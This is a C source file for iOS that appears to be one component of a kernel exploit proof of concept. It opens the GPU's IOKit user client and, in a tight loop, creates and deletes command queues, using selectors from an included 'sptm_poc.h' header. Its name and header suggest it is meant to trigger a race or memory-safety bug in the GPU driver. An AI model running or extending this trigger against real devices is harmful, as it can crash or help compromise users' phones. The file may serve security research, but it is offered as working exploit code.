/*
 * trigger_gpu_queue.c — standalone single-thread IOKit GPU queue churn.
 * Uses constants from sptm_poc.h so selectors/offsets stay in sync.
 *
 * Build:
 *   xcrun -sdk iphoneos clang -arch arm64e -O2 -miphoneos-version-min=17.0 \
 *     -framework IOKit -framework CoreFoundation \
 *     -I. -o trigger_gpu_queue trigger_gpu_queue.c
 */

#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <unistd.h>
#include <IOKit/IOKitLib.h>
#include "sptm_poc.h"

static io_connect_t open_gpu_client(void) {
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("IOGPUDevice"));
    if (!svc) {
        svc = IOServiceGetMatchingService(
            kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG16P"));
    }
    if (!svc) return MACH_PORT_NULL;

    io_connect_t conn = MACH_PORT_NULL;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    return (kr == KERN_SUCCESS) ? conn : MACH_PORT_NULL;
}

int main(int argc, char **argv) {
    int loops      = (argc > 1) ? atoi(argv[1]) : DEFAULT_ITERATIONS;
    int delay_us   = (argc > 2) ? atoi(argv[2]) : DEFAULT_QUEUE_CHURN_US;

    io_connect_t conn = open_gpu_client();
    if (conn == MACH_PORT_NULL) {
        fprintf(stderr, "failed to open IOGPUDevice user client\n");
        return 1;
    }

    int ok = 0, fail = 0;
    for (int i = 0; i < loops; i++) {
        uint64_t qid = 0;
        size_t out_sz = sizeof(qid);
        kern_return_t kr = IOConnectCallScalarMethod(
            conn, SEL_NEW_COMMAND_QUEUE, NULL, 0, &qid, &out_sz);

        if (kr == KERN_SUCCESS && qid != 0) {
            kr = IOConnectCallScalarMethod(
                conn, SEL_DELETE_COMMAND_QUEUE, &qid, 1, NULL, NULL);
            if (kr == KERN_SUCCESS) ok++;
            else fail++;
        } else {
            fail++;
        }
        usleep(delay_us);
    }

    printf("trigger_gpu_queue done: ok=%d fail=%d\n", ok, fail);
    IOServiceClose(conn);
    return (ok > 0) ? 0 : 2;
}